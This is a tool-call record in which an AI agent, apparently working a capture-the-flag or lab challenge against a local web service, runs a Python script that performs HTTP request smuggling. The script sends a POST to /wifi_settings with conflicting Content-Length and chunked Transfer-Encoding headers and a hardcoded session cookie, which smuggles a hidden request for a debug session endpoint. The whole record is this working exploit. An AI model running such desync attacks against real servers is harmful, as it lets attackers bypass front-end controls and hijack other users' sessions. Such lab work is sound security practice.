# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef smug(smuggled, follow):\n    inner=f'GET {smuggled} HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nConnection: close\\r\\n\\r\\n'\n    prefix='0\\r\\n\\r\\n'\n    body=(prefix+inner).encode()\n    data=(f'POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data)\n    import time; time.sleep(0.8)\n    s.sendall(follow.encode())\n    s.settimeout(3)\n    buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close()\n    return buf\n\nbuf=smug('/wifi_settings?debug=session','GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session='+COOKIE+'\\r\\n\\r\\n')\nprint('LEN',len(buf))\nimport re\nparts=buf.split(b'HTTP/1.1 ')\nfor i,p in enumerate(parts[1:],1):\n    print(f'--- response {i} (first 300) ---')\n    print(p[:300].decode(errors='replace'))\nopen('/tmp/hrs_smug1.bin','wb').write(buf)\nEOF"},"identifier":"smuggle_debug_session"}
```

